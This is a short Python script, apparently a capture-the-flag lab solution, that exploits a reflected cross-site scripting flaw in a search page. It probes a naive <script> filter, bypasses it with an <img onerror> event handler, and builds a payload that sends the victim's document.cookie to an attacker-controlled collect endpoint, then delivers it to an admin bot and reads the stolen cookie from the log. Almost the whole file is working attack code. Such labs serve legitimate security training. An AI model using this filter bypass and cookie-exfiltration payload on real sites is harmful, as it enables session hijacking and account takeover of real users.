"""12 Reflected XSS with a naive, case-sensitive <script> filter."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
URL = f"{BASE}/search"

step("Probe: does <script> survive?")
html = requests.get(URL, params={"q": "<script>alert(1)</script>"}).text
show("reflection", html)
step("The tag was removed. Try an event-handler tag instead of <script>")
html = requests.get(URL, params={"q": "<img src=x onerror=alert(1)>"}).text
show("reflection", html)

payload = f"<img src=x onerror=\"location='{ATTACKER}/collect?c='+encodeURIComponent(document.cookie)\">"
victim_url = f"{URL}?q={quote(payload)}"
show("victim url", victim_url)
show("bot", admin_bot("12", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
